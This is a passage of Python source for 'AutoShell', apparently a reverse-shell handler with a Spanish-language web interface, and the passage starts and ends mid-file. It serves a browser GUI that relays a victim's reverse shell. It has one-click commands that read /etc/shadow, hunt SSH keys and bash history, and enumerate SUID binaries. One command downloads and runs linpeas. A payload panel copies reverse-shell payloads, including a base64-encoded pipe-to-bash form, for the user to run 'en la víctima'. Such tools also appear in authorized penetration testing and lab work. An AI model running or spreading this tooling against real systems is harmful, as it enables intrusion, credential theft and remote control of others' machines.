e.preventDefault();if(hidx.v>0)hidx.v--;else{hidx.v=-1;inp.value=\'\';return;}inp.value=hist[hidx.v]||\'\';\n    }else if(e.key===\'Tab\'){\n      e.preventDefault();if(ws&&ws.readyState===1)ws.send(JSON.stringify({type:\'input\',data:\'\\t\'}));\n    }else if(e.ctrlKey){\n      const map={\'c\':\'\\x03\',\'d\':\'\\x04\',\'l\':\'\\x0c\',\'z\':\'\\x1a\',\'a\':\'\\x01\',\'e\':\'\\x05\'};\n      if(map[e.key]&&ws&&ws.readyState===1){e.preventDefault();ws.send(JSON.stringify({type:\'input\',data:map[e.key]}));}\n    }\n  });\n}\n\nfunction sendCmd(cmd){\n  const ws=activeTab===\'local\'?wsLocal:wsShell;\n  if(ws&&ws.readyState===1)ws.send(JSON.stringify({type:\'input\',data:cmd+\'\\n\'}));\n  else notify(\'Terminal no disponible\',\'err\');\n}\nfunction clearActiveTerm(){document.getElementById(activeTab===\'local\'?\'out-local\':\'out-shell\').innerHTML=\'\';}\nfunction reconnectLocal(){clearTimeout(reconnTL);connectLocalWS();}\n\nfunction switchTermTab(tab){\n  activeTab=tab;\n  document.querySelectorAll(\'.term-pane\').forEach(p=>p.classList.remove(\'active\'));\n  document.querySelectorAll(\'.t-tab\').forEach(t=>t.classList.remove(\'active\'));\n  document.getElementById(\'pane-\'+tab).classList.add(\'active\');\n  document.getElementById(tab===\'local\'?\'local-tab\':\'shell-tab\').classList.add(\'active\');\n  setTimeout(()=>{\n    const inp=document.getElementById(tab===\'local\'?\'inp-local\':\'inp-shell\');\n    if(inp)inp.focus();\n    if(tab===\'local\')setDot(\'ok\',\'Local PTY activa\');\n    else setDot(shellLive?\'ok\':\'wait\',shellLive?\'Reverse shell activa\':\'Esperando...\');\n  },20);\n}\n\nfunction setDot(cls,txt){\n  document.getElementById(\'status-dot\').className=cls;\n  const s=document.getElementById(\'status-text\');s.textContent=txt;\n  s.style.color=cls===\'ok\'?\'var(--green)\':cls===\'wait\'?\'var(--yellow)\':\'var(--red)\';\n}\n\nfunction switchSTab(panel,el){\n  document.querySelectorAll(\'.s-tab\').forEach(t=>t.classList.remove(\'active\'));\n  el.classList.add(\'active\');\n  [\'cmds\',\'payloads\',\'info\'].forEach(id=>\n    document.getElementById(\'panel-\'+id).style.display=id===panel?\'block\':\'none\');\n  if(panel===\'info\')document.getElementById(\'ii-web\').textContent=window.location.host;\n}\n\nfunction buildQuickBtns(){\n  const c=document.getElementById(\'quick-btns\');\n  QCMDS.forEach(q=>{\n    const b=document.createElement(\'button\');\n    b.className=\'quick-btn\';b.title=q.cmd;\n    b.innerHTML=`<span class="qicon">${q.icon}</span><span class="qlabel">${q.label}</span>`;\n    b.onclick=()=>{sendCmd(q.cmd);addLog(\'▶ \'+q.label,\'info\');};\n    c.appendChild(b);\n  });\n}\n\nfunction buildPayloadSelect(){\n  const sel=document.getElementById(\'payload-key\');\n  Object.entries(PAYLOADS).forEach(([k,v])=>{\n    const o=document.createElement(\'option\');o.value=k;o.textContent=v.name;sel.appendChild(o);\n  });\n  updatePayloadBox();\n  const first=Object.values(PAYLOADS)[0];\n  if(first)document.getElementById(\'waiting-payload\').textContent=first.raw;\n}\nfunction updatePayloadBox(){\n  const k=document.getElementById(\'payload-key\').value,r=PAYLOADS[k]?.raw||\'\';\n  document.getElementById(\'payload-box\').textContent=r;\n  document.getElementById(\'waiting-payload\').textContent=r;\n}\nfunction copyPayload(b64){\n  const k=document.getElementById(\'payload-key\').value,raw=PAYLOADS[k]?.raw||\'\';\n  const text=b64?`echo ${btoa(unescape(encodeURIComponent(raw)))} | base64 -d | bash`:raw;\n  navigator.clipboard.writeText(text).then(()=>notify(\'📋 Copiado\',\'ok\')).catch(()=>notify(\'Error\',\'err\'));\n}\n\nfunction addLog(msg,type=\'info\'){\n  const log=document.getElementById(\'session-log\'),ts=new Date().toLocaleTimeString(\'es\',{hour12:false});\n  const d=document.createElement(\'div\');d.className=\'log-entry \'+type;\n  d.innerHTML=`<span class="log-ts">${ts}</span> ${msg}`;\n  log.appendChild(d);log.scrollTop=log.scrollHeight;\n}\nfunction notify(msg,type=\'info\'){\n  const c=document.getElementById(\'notif\'),d=document.createElement(\'div\');\n  d.className=\'notif-item \'+type;d.textContent=msg;c.appendChild(d);\n  setTimeout(()=>{d.style.animation=\'slideOut .3s ease forwards\';setTimeout(()=>d.remove(),300);},2800);\n}\n\nfunction showExitModal(){document.getElementById(\'modal-overlay\').classList.add(\'show\');}\nfunction hideExitModal(){document.getElementById(\'modal-overlay\').classList.remove(\'show\');}\nfunction confirmExit(){\n  _exiting=true;document.getElementById(\'modal-overlay\').classList.remove(\'show\');\n  notify(\'⏻ Cerrando...\',\'err\');\n  if(wsLocal)try{wsLocal.close()}catch(_){};\n  if(wsShell)try{wsShell.close()}catch(_){};\n  fetch(\'/api/shutdown\',{method:\'POST\'}).finally(()=>{\n    setTimeout(()=>{\n      document.body.innerHTML=\'<div style="display:flex;align-items:center;justify-content:center;height:100vh;background:#0d1117;color:#ff4757;font-family:Courier,monospace;text-align:center"><div><div style="font-size:40px;margin-bottom:16px">⏻</div><b>AutoShell cerrado</b><div style="font-size:11px;color:#8b949e;margin-top:8px">Puedes cerrar esta pestaña</div></div></div>\';\n    },600);\n  });\n}\n\nlet _dbgAuto=false,_dbgTimer=null;\nfunction debugPoll(){\n  fetch(\'/api/debug\').then(r=>r.json()).then(data=>{\n    const log=document.getElementById(\'dbg-log\');\n    log.innerHTML=(data.log||[]).map(l=>{\n      let c=\'#8b949e\';\n      if(l.includes(\'FAIL\')||l.includes(\'Error\'))c=\'#ff4757\';\n      else if(l.includes(\'shell_connected\')||l.includes(\'alive=True\'))c=\'#3fb950\';\n      else if(l.includes(\'broadcast\')||l.includes(\'send\'))c=\'#00d4aa\';\n      else if(l.includes(\'WS\'))c=\'#388bfd\';\n      else if(l.includes(\'TCP\'))c=\'#d29922\';\n      return `<div style="color:${c};white-space:pre-wrap">${l}</div>`;\n    }).join(\'\');log.scrollTop=log.scrollHeight;\n    document.getElementById(\'dbg-state\').innerHTML=`\n      <div><span style="color:#8b949e">rev.alive</span> <span style="color:${data.rev_alive?\'#3fb950\':\'#ff4757\'};font-weight:700">${data.rev_alive}</span></div>\n      <div><span style="color:#8b949e">rev.addr</span> <span style="color:#d29922">${data.rev_addr}</span></div>\n      <div><span style="color:#8b949e">ws_clients</span> <span style="color:#00d4aa">${data.ws_clients}</span></div>\n      <hr style="border-color:#30363d;margin:4px 0">\n      <div><span style="color:#8b949e">wsLocal</span> <span style="color:#e6edf3">${wsLocal?[\'CONNECTING\',\'OPEN\',\'CLOSING\',\'CLOSED\'][wsLocal.readyState]:\'null\'}</span></div>\n      <div><span style="color:#8b949e">wsShell</span> <span style="color:#e6edf3">${wsShell?[\'CONNECTING\',\'OPEN\',\'CLOSING\',\'CLOSED\'][wsShell.readyState]:\'null\'}</span></div>\n      <div><span style="color:#8b949e">shellLive</span> <span style="color:${shellLive?\'#3fb950\':\'#ff4757\'}">${shellLive}</span></div>\n      <div><span style="color:#8b949e">activeTab</span> <span style="color:#e6edf3">${activeTab}</span></div>`;\n    document.getElementById(\'dbg-status\').textContent=\'updated \'+new Date().toLocaleTimeString(\'es\',{hour12:false});\n  }).catch(e=>document.getElementById(\'dbg-status\').textContent=\'error: \'+e.message);\n}\nfunction debugAutoToggle(){\n  _dbgAuto=!_dbgAuto;\n  const btn=document.getElementById(\'dbg-auto-btn\');\n  btn.textContent=`Auto: ${_dbgAuto?\'ON ●\':\'OFF\'}`;\n  btn.style.color=_dbgAuto?\'#3fb950\':\'#d29922\';\n  if(_dbgAuto){_dbgTimer=setInterval(debugPoll,800);debugPoll();}else clearInterval(_dbgTimer);\n}\nfunction debugClear(){document.getElementById(\'dbg-log\').innerHTML=\'\';}\nlet _dbgHidden=false;\nfunction toggleDebugPanel(){\n  _dbgHidden=!_dbgHidden;\n  const p=document.getElementById(\'debug-panel\'),sp=document.getElementById(\'debug-spacer\');\n  p.style.height=sp.style.height=_dbgHidden?\'32px\':\'200px\';\n  document.getElementById(\'dbg-toggle-btn\').textContent=_dbgHidden?\'▲ Mostrar\':\'▼ Ocultar\';\n}\n\nwindow.onload=()=>{\n  buildQuickBtns();buildPayloadSelect();\n  setupInput(\'inp-local\',()=>wsLocal,histL,hidxL);\n  setupInput(\'inp-shell\',()=>wsShell,histS,hidxS);\n  connectLocalWS();connectShellWS();\n  setDot(\'wait\',\'Conectando...\');\n  addLog(\'AutoShell GUI iniciado\',\'ok\');\n  addLog(\'Target: \'+window.__AS.ip+\':\'+window.__AS.port,\'info\');\n  setTimeout(debugAutoToggle,500);\n};\n'

def build_html(state: dict) -> str:
    ip   = html.escape(state["ip"])
    port = state["port"]
    config_json = json.dumps(json.dumps({
        "ip":   state["ip"],
        "port": state["port"],
        "payloads": {
            k: {"name": v[0], "raw": v[1].format(ip=state["ip"], port=state["port"])}
            for k, v in PAYLOAD_CATALOG.items()
        },
        "qcmds": [
            {"label":"SUID Finder","icon":"\U0001f50d","cmd":"find / -type f -perm -4000 -ls 2>/dev/null"},
            {"label":"SGID Finder","icon":"\U0001f4c2","cmd":"find / -type f -perm -2000 -ls 2>/dev/null"},
            {"label":"Writable dirs","icon":"\u270f","cmd":"find / -writable -type d 2>/dev/null | grep -v proc"},
            {"label":"Cron jobs","icon":"\u23f0","cmd":"cat /etc/crontab; ls -la /etc/cron*"},
            {"label":"Sudo permisos","icon":"\u26a1","cmd":"sudo -l 2>/dev/null"},
            {"label":"Usuarios sistema","icon":"\U0001f465","cmd":"cat /etc/passwd | grep -v nologin | grep -v false"},
            {"label":"Red activa","icon":"\U0001f310","cmd":"ss -tulnp 2>/dev/null || netstat -tulnp 2>/dev/null"},
            {"label":"Procesos root","icon":"\U0001f512","cmd":"ps aux | grep root"},
            {"label":"Variables entorno","icon":"\U0001f527","cmd":"env"},
            {"label":"Capabilities","icon":"\U0001f48e","cmd":"getcap -r / 2>/dev/null"},
            {"label":"SSH keys","icon":"\U0001f5dd","cmd":"find / -name \'id_rsa\' -o -name \'authorized_keys\' 2>/dev/null"},
            {"label":"OS info","icon":"\U0001f4bb","cmd":"uname -a && cat /etc/os-release 2>/dev/null"},
            {"label":"Historial bash","icon":"\U0001f4dc","cmd":"cat ~/.bash_history 2>/dev/null | tail -50"},
            {"label":"/etc/shadow","icon":"\U0001f576","cmd":"cat /etc/shadow 2>/dev/null"},
            {"label":"Linpeas (wget)","icon":"\U0001f680","cmd":"wget -q https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh 2>/dev/null"},
            {"label":"Limpiar pantalla","icon":"\U0001f9f9","cmd":"clear"},
        ]
    }))
    return f"""<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>AutoShell — {ip}:{port}</title>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
:root{{--bg:#0d1117;--bg2:#161b22;--bg3:#1c2128;--border:#30363d;
  --accent:#00d4aa;--accent2:#388bfd;--red:#ff4757;--green:#3fb950;
  --yellow:#d29922;--text:#e6edf3;--dim:#8b949e;--font:'Courier New',Courier,monospace}}
body{{background:var(--bg);color:var(--text);font-family:var(--font);
  height:100vh;display:flex;flex-direction:column;overflow:hidden}}
#topbar{{height:44px;min-height:44px;background:var(--bg2);border-bottom:1px solid var(--border);
  display:flex;align-items:center;padding:0 16px;gap:12px}}
.logo{{font-size:15px;font-weight:700;color:var(--accent)}}
.badge{{background:var(--bg3);border:1px solid var(--border);border-radius:4px;padding:2px 10px;font-size:11px;color:var(--dim)}}
.badge b{{color:var(--accent)}}
#status-dot{{width:8px;height:8px;border-radius:50%;background:var(--dim);transition:all .3s;flex-shrink:0}}
#status-dot.ok{{background:var(--green);box-shadow:0 0 6px var(--green)}}
#status-dot.wait{{background:var(--yellow);box-shadow:0 0 6px var(--yellow);animation:blink 1.2s infinite}}
#status-dot.err{{background:var(--red);box-shadow:0 0 6px var(--red)}}
@keyframes blink{{0%,100%{{opacity:1}}50%{{opacity:.3}}}}
#status-text{{font-size:11px;color:var(--dim)}}
.sp{{flex:1}}
#btn-exit{{background:transparent;border:1px solid #3a1010;color:#ff6b6b;
  padding:4px 14px;border-radius:6px;font-family:var(--font);font-size:11px;cursor:pointer}}
#btn-exit:hover{{background:var(--red);color:#fff}}
#layout{{display:flex;flex:1;overflow:hidden}}
#sidebar{{width:240px;min-width:240px;background:var(--bg2);
  border-right:1px solid var(--border);display:flex;flex-direction:column}}
#stabs{{display:flex;border-bottom:1px solid var(--border)}}
.s-tab{{flex:1;padding:9px 4px;text-align:center;font-size:10px;font-weight:700;
  letter-spacing:.8px;color:var(--dim);cursor:pointer;text-transform:uppercase;
  border-bottom:2px solid transparent;transition:all .2s}}
.s-tab.active{{color:var(--accent);border-bottom-color:var(--accent)}}
.s-tab:hover{{color:var(--text)}}
#scontent{{flex:1;overflow-y:auto;padding:8px}}
#scontent::-webkit-scrollbar{{width:3px}}
#scontent::-webkit-scrollbar-thumb{{background:var(--border)}}
.stitle{{font-size:9px;color:var(--dim);letter-spacing:1px;text-transform:uppercase;padding:8px 6px 4px}}
.quick-btn{{display:flex;align-items:center;gap:8px;width:100%;padding:6px 10px;
  background:var(--bg3);border:1px solid var(--border);border-radius:5px;
  color:var(--text);font-family:var(--font);font-size:11px;cursor:pointer;margin-bottom:3px;text-align:left}}
.quick-btn:hover{{border-color:var(--accent);color:var(--accent)}}
.qicon{{font-size:13px;flex-shrink:0}}.qlabel{{flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}}
.irow{{display:flex;justify-content:space-between;padding:6px 8px;border-bottom:1px solid var(--border);font-size:11px}}
.irow .k{{color:var(--dim)}}.irow .v{{color:var(--accent);font-weight:700}}
#session-log{{background:var(--bg);border:1px solid var(--border);border-radius:5px;
  padding:6px;font-size:10px;line-height:1.6;max-height:160px;overflow-y:auto;margin-top:6px}}
.log-entry{{color:var(--dim)}}.log-entry.ok{{color:var(--green)}}.log-entry.err{{color:var(--red)}}.log-entry.info{{color:var(--accent2)}}
.log-ts{{color:var(--dim);font-size:9px}}
select.psel{{width:100%;padding:6px;background:var(--bg3);border:1px solid var(--border);
  border-radius:5px;color:var(--text);font-family:var(--font);font-size:11px;margin-bottom:6px}}
#payload-box{{background:var(--bg);border:1px solid var(--border);border-radius:5px;
  padding:8px;font-size:10px;color:var(--dim);word-break:break-all;min-height:60px;max-height:100px;overflow-y:auto;margin-bottom:6px}}
.payload-btn{{width:100%;padding:6px;border-radius:5px;font-family:var(--font);font-size:11px;
  cursor:pointer;margin-bottom:4px;border:1px solid var(--border);background:var(--bg3);color:var(--text)}}
.payload-btn:hover{{border-color:var(--accent2);color:var(--accent2)}}
#tarea{{flex:1;display:flex;flex-direction:column;overflow:hidden}}
#ttabs{{display:flex;background:var(--bg2);border-bottom:1px solid var(--border);padding:0 12px;gap:4px;align-items:flex-end}}
.t-tab{{padding:8px 16px;font-size:11px;font-weight:700;cursor:pointer;border-bottom:2px solid transparent;
  color:var(--dim);display:flex;align-items:center;gap:6px;text-transform:uppercase;letter-spacing:.5px}}
.t-tab.active{{color:var(--accent);border-bottom-color:var(--accent)}}
.t-tab:hover{{color:var(--text)}}
.tab-dot{{width:7px;height:7px;border-radius:50%;background:var(--dim);flex-shrink:0}}
.t-tab.active .tab-dot{{background:var(--accent)}}
#shell-tab.waiting .tab-dot{{background:var(--yellow);animation:blink 1.2s infinite}}
#shell-tab.live .tab-dot{{background:var(--green)}}
.tsp{{flex:1}}
#tctrl{{display:flex;gap:6px;padding:6px 0}}
.tc{{background:var(--bg3);border:1px solid var(--border);color:var(--dim);
  padding:3px 10px;border-radius:4px;font-family:var(--font);font-size:10px;cursor:pointer;font-weight:700}}
.tc:hover{{border-color:var(--accent);color:var(--accent)}}
#tpanes{{flex:1;position:relative;overflow:hidden}}
.term-pane{{position:absolute;inset:0;display:none;flex-direction:column;overflow:hidden}}
.term-pane.active{{display:flex}}
.term-out{{flex:1;overflow-y:auto;overflow-x:hidden;padding:8px 12px;
  font-family:var(--font);font-size:13px;line-height:1.4;background:var(--bg);cursor:text}}
.term-out::-webkit-scrollbar{{width:4px}}
.term-out::-webkit-scrollbar-thumb{{background:var(--border);border-radius:2px}}
.term-input-row{{display:flex;align-items:center;padding:4px 12px 6px;
  background:var(--bg);border-top:1px solid var(--border);flex-shrink:0}}
.term-prompt{{color:var(--accent);margin-right:6px;font-size:13px}}
.term-input{{flex:1;background:transparent;border:none;outline:none;
  color:var(--text);font-family:var(--font);font-size:13px;caret-color:var(--accent)}}
#shell-waiting{{position:absolute;inset:0;background:var(--bg);z-index:5;
  display:flex;flex-direction:column;align-items:center;justify-content:center}}
#shell-waiting.hidden{{display:none}}
.wicon{{font-size:44px;margin-bottom:16px;animation:blink 1.5s infinite}}
.wtitle{{font-size:15px;font-weight:700;color:var(--yellow);margin-bottom:8px}}
.wsub{{font-size:11px;color:var(--dim);text-align:center;line-height:1.8}}
.wsub code{{color:var(--accent);background:var(--bg3);padding:2px 8px;border-radius:4px;word-break:break-all;display:inline-block;max-width:500px}}
#shell-input-row{{display:none}}
#modal-overlay{{position:fixed;inset:0;background:rgba(0,0,0,.85);z-index:9999;
  display:none;align-items:center;justify-content:center;backdrop-filter:blur(4px)}}
#modal-overlay.show{{display:flex}}
#modal{{background:var(--bg2);border:1px solid var(--border);border-radius:10px;padding:28px 36px;text-align:center;max-width:360px;width:90%}}
#modal h2{{font-size:18px;color:var(--red);margin-bottom:10px}}
#modal p{{font-size:12px;color:var(--dim);line-height:1.7;margin-bottom:20px}}
.mrow{{display:flex;gap:10px;justify-content:center}}
.mbtn{{padding:8px 24px;border-radius:6px;font-family:var(--font);font-size:12px;cursor:pointer;font-weight:700;border:none}}
.mbtn.cancel{{background:var(--bg3);border:1px solid var(--border);color:var(--text)}}
.mbtn.go{{background:var(--red);color:#fff}}
#notif{{position:fixed;bottom:16px;right:16px;z-index:8000;display:flex;flex-direction:column;gap:6px;pointer-events:none}}
.notif-item{{padding:8px 14px;border-radius:6px;font-size:11px;font-weight:700;border-left:3px solid;pointer-events:none}}
.notif-item.ok{{background:#0d2018;border-color:var(--green);color:var(--green)}}
.notif-item.err{{background:#200d0d;border-color:var(--red);color:var(--red)}}
.notif-item.info{{background:#0d1520;border-color:var(--accent2);color:var(--accent2)}}
@keyframes slideOut{{from{{opacity:1}}to{{opacity:0;transform:translateX(16px)}}}}
#debug-panel{{position:fixed;bottom:0;left:0;right:0;height:200px;z-index:99999;
  background:#050709;border-top:2px solid var(--red);display:flex;flex-direction:column;font-family:var(--font);transition:height .2s}}
#dbg-hdr{{display:flex;align-items:center;gap:8px;padding:4px 12px;
  background:var(--bg2);border-bottom:1px solid var(--border);flex-shrink:0}}
#dbg-hdr>span:first-child{{color:var(--red);font-size:11px;font-weight:700}}
#dbg-status{{font-size:10px;color:var(--dim);flex:1}}
.dbg-btn{{background:var(--bg3);border:1px solid var(--border);color:var(--accent);
  padding:2px 8px;border-radius:4px;font-family:var(--font);font-size:10px;cursor:pointer}}
#dbg-body{{display:flex;flex:1;overflow:hidden}}
#dbg-log{{flex:2;overflow-y:auto;padding:6px 10px;font-size:10px;line-height:1.6;color:var(--dim);border-right:1px solid var(--border)}}
#dbg-state{{flex:1;overflow-y:auto;padding:6px 10px;font-size:10px;line-height:1.8;color:var(--text)}}
#debug-spacer{{height:200px}}
</style>
</head>
<body>
<div id="topbar">
  <span class="logo">⚡ AutoShell</span>
  <div class="badge">target <b>{ip}:{port}</b></div>
  <div id="status-dot" class="wait"></div>
  <span id="status-text">Conectando...</span>
  <div class="sp"></div>
  <button id="btn-exit" onclick="showExitModal()">⏻ SALIR</button>
</div>
<div id="layout">
  <div id="sidebar">
    <div id="stabs">
      <div class="s-tab active" onclick="switchSTab('cmds',this)">Comandos</div>
      <div class="s-tab" onclick="switchSTab('payloads',this)">Payloads</div>
      <div class="s-tab" onclick="switchSTab('info',this)">Sesión</div>
    </div>
    <div id="scontent">
      <div id="panel-cmds"><div class="stitle">Enumeración rápida</div><div id="quick-btns"></div></div>
      <div id="panel-payloads" style="display:none">
        <div class="stitle">Generar payload</div>
        <select class="psel" id="payload-key" onchange="updatePayloadBox()"></select>
        <div id="payload-box"></div>
        <button class="payload-btn" onclick="copyPayload(false)">📋 Copiar raw</button>
        <button class="payload-btn" onclick="copyPayload(true)">🔐 Copiar Base64</button>
      </div>
      <div id="panel-info" style="display:none">
        <div class="stitle">Información</div>
        <div class="irow"><span class="k">IP atacante</span><span class="v">{ip}</span></div>
        <div class="irow"><span class="k">Puerto</span><span class="v">{port}</span></div>
        <div class="irow"><span class="k">Web UI</span><span class="v" id="ii-web">—</span></div>
        <div class="irow"><span class="k">Local PTY</span><span class="v" id="ii-local">—</span></div>
        <div class="irow"><span class="k">Reverse shell</span><span class="v" id="ii-shell">Esperando...</span></div>
        <div class="stitle" style="margin-top:8px">Log</div>
        <div id="session-log"></div>
      </div>
    </div>
  </div>
  <div id="tarea">
    <div id="ttabs">
      <div class="t-tab active" id="local-tab" onclick="switchTermTab('local')">
        <span class="tab-dot"></span>Local PTY</div>
      <div class="t-tab waiting" id="shell-tab" onclick="switchTermTab('shell')">
        <span class="tab-dot"></span>Reverse Shell</div>
      <div class="tsp"></div>
      <div id="tctrl">
        <button class="tc" onclick="clearActiveTerm()">Limpiar</button>
        <button class="tc" onclick="reconnectLocal()">↺ Local</button>
        <button class="tc" onclick="sendCmd('id && hostname && whoami')">Whoami</button>
      </div>
    </div>
    <div id="tpanes">
      <div class="term-pane active" id="pane-local">
        <div class="term-out" id="out-local" onclick="document.getElementById('inp-local').focus()"></div>
        <div class="term-input-row">
          <span class="term-prompt">❯</span>
          <input class="term-input" id="inp-local" type="text" autocomplete="off" spellcheck="false" placeholder="escribe un comando...">
        </div>
      </div>
      <div class="term-pane" id="pane-shell">
        <div id="shell-waiting">
          <div class="wicon">🎯</div>
          <div class="wtitle">Esperando reverse shell...</div>
          <div class="wsub">Ejecuta el payload en la víctima:<br><br>
            <code id="waiting-payload">cargando...</code><br><br>
            Se activará automáticamente al conectar.</div>
        </div>
        <div class="term-out" id="out-shell" onclick="document.getElementById('inp-shell').focus()"></div>
        <div class="term-input-row" id="shell-input-row">
          <span class="term-prompt">❯</span>
          <input class="term-input" id="inp-shell" type="text" autocomplete="off" spellcheck="false" placeholder="escribe un comando...">
        </div>
      </div>
    </div>
  </div>
</div>
<div id="modal-overlay">
  <div id="modal">
    <h2>⚠ Confirmar salida</h2>
    <p>Cierra el servidor, sesiones y proceso Python.<br><br><b>¿Seguro?</b></p>
    <div class="mrow">
      <button class="mbtn cancel" onclick="hideExitModal()">Cancelar</button>
      <button class="mbtn go" onclick="confirmExit()">Sí, cerrar todo</button>
    </div>
  </div>
</div>
<div id="notif"></div>
<div id="debug-panel">
  <div id="dbg-hdr">
    <span>🐛 DEBUG</span>
    <span id="dbg-status">-</span>
    <button class="dbg-btn" onclick="debugPoll()">↺ Refresh</button>
    <button class="dbg-btn" id="dbg-auto-btn" onclick="debugAutoToggle()">Auto: OFF</button>
    <button class="dbg-btn" onclick="debugClear()">Clear</button>
    <button class="dbg-btn" id="dbg-toggle-btn" onclick="toggleDebugPanel()">▼ Ocultar</button>
  </div>
  <div id="dbg-body">
    <div id="dbg-log">esperando...</div>
    <div id="dbg-state"></div>
  </div>
</div>
<div id="debug-spacer"></div>
<script>window.__AS = JSON.parse({config_json});</script>
<script src="/app.js"></script>
</body>
</html>"""


# ═════════════════════════════════════════════════════════════════════════════
#  HTTP + WebSocket server
# ═════════════════════════════════════════════════════════════════════════════
_gui_state: dict = {}
_shutdown_event = threading.Event()
_http_server: HTTPServer | None = None


class AutoShellHandler(BaseHTTPRequestHandler):

    def log_message(self, fmt, *args):
        code = 0
        for candidate in args:
            try: code = int(candidate); break
            except (ValueError, TypeError): continue
        if code >= 400:
            print(f"  {C.DIM}[web] {fmt % args}{C.RESET}")

    def do_GET(self):
        if self.path in ("/", "/index.html"):
            body = build_html(_gui_state).encode()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        elif self.path in ("/ws/terminal", "/ws/shell"):
            ws_key = self.headers.get("Sec-WebSocket-Key", "")
            if not ws_key:
                _dbg(f"WS upgrade rejected: missing Sec-WebSocket-Key")
                self.send_error(400); return
            import hashlib as _hs, base64 as _b64
            _WS_MAGIC = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
            accept = _b64.b64encode(
                _hs.sha1((ws_key + _WS_MAGIC).encode()).digest()
            ).decode()
            resp = (
                "HTTP/1.1 101 Switching Protocols\r\n"
                "Upgrade: websocket\r\nConnection: Upgrade\r\n"
                f"Sec-WebSocket-Accept: {accept}\r\n\r\n"
            )
            self.connection.sendall(resp.encode())
            _dbg(f"WS handshake OK for {self.path} (key={ws_key[:8]}...)")
            if self.path == "/ws/terminal":
                self._handle_local_pty(self.connection)
            else:
                self._handle_shell_ws(self.connection)

        elif self.path == "/app.js":
            body = _APP_JS.encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/javascript; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-cache")
            self.end_headers()
            self.wfile.write(body)

        elif self.path == "/api/debug":
            self.do_GET_debug()

        elif self.path == "/api/status":
            body = json.dumps({
                "alive": _rev_session.alive,
                "addr":  str(_rev_session.addr),
                "ws_clients": len(_rev_session._ws_clients),
                "log_tail": _debug_log[-10:],
            }).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        else:
            self.send_error(404)

    def do_GET_debug(self):
        body = json.dumps({
            "log": _debug_log[-100:],
            "rev_alive": _rev_session.alive,
            "rev_addr": str(_rev_session.addr),
            "ws_clients": len(_rev_session._ws_clients),
        }).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        if self.path == "/api/shutdown":
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(b'{"ok":true}')
            threading.Thread(target=_do_shutdown, daemon=True).start()
        else:
            self.send_error(404)

    def _handle_local_pty(self, conn: socket.socket):
        sess = PtySession(cols=220, rows=50)
        sess.start()
        print(f"  {C.GREEN}[web] Local PTY iniciada (pid={sess.pid}){C.RESET}")
        stop = threading.Event()

        def pty_to_ws():
            while not stop.is_set() and sess.alive:
                data = sess.read()
                if data is None:
                    break
                elif data:
                    msg = json.dumps({"type": "output", "data": data.decode(errors="replace")}).encode()
                    if not _ws_send_frame(conn, msg):
                        break
            stop.set()

        threading.Thread(target=pty_to_ws, daemon=True).start()
        try:
            while not stop.is_set():
                frame = _ws_recv_frame(conn)
                if frame is None:
                    _dbg("WS /ws/terminal: recv_frame→None, cerrando")
                    break
                try:
                    m = json.loads(frame.decode())
                    if m.get("type") == "input":
                        sess.write(m["data"].encode())
                    elif m.get("type") == "resize":
                        sess.resize(int(m.get("cols", 80)), int(m.get("rows", 24)))
                except Exception as e:
                    _dbg(f"WS /ws/terminal: frame parse error: {e}")
        except Exception as e:
            _dbg(f"WS /ws/terminal: loop exception: {e}")
        stop.set()
        sess.close()
        print(f"  {C.DIM}[web] Local PTY cerrada (pid={sess.pid}){C.RESET}")

    def _handle_shell_ws(self, conn: socket.socket):
        _dbg("WS /ws/shell: handshake OK, registrando cliente")
        _rev_session.add_ws_client(conn)
        _dbg(f"WS /ws/shell: add_ws_client done | alive={_rev_session.alive} | "
             f"clientes={len(_rev_session._ws_clients)}")
        try:
            while True:
                frame = _ws_recv_frame(conn)
                if frame is None:
                    _dbg("WS /ws/shell: recv_frame→None, cerrando conexión")
                    break
                try:
                    m = json.loads(frame.decode())
                    t = m.get("type", "?")
                    if t == "input":
                        _rev_session.send_input(m["data"].encode())
                    elif t == "resize":
                        _rev_session.resize(int(m.get("cols", 80)), int(m.get("rows", 24)))
                    elif t == "ping":
                        _ws_send_frame(conn, json.dumps({"type": "pong"}).encode())
                except Exception as e:
                    _dbg(f"WS /ws/shell: frame parse error: {e}")
        except Exception as e:
            _dbg(f"WS /ws/shell: loop exception: {e}")
        _rev_session.remove_ws_client(conn)
        _dbg("WS /ws/shell: cliente desuscrito")


def _do_shutdown():
    time.sleep(0.3)
    print(f"\n{C.RED}[!] Shutdown solicitado. Cerrando...{C.RESET}")
    _shutdown_event.set()
    global _http_server
    if _http_server:
        try: _http_server.shutdown()
        except: pass
    os.kill(os.getpid(), signal.SIGTERM)


def launch_web_gui(web_port: int, state: dict):
    global _gui_state, _http_server
    _gui_state = state
    try:
        _http_server = ThreadingHTTPServer(("0.0.0.0", web_port), AutoShellHandler)
    except OSError as e:
        print(f"{C.RED}[!] Puerto web {web_port}: {e}{C.RESET}"); sys.exit(1)
    threading.Thread(target=_http_server.serve_forever, daemon=True).start()
    url = f"http://127.0.0.1:{web_port}"
    print(f"{C.GREEN}{C.BOLD}[+] GUI web activa → {url}{C.RESET}")
    print(f"{C.DIM}    Abre esa URL en tu navegador. Ctrl+C para salir.{C.RESET}\n")
    xdg = shutil.which("xdg-open") or shutil.which("open")
    if xdg:
        try: subprocess.Popen([xdg, url], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except: pass

# ═════════════════════════════════════════════════════════════════════════════
#  Main
# ═════════════════════════════════════════════════════════════════════════════
def main():
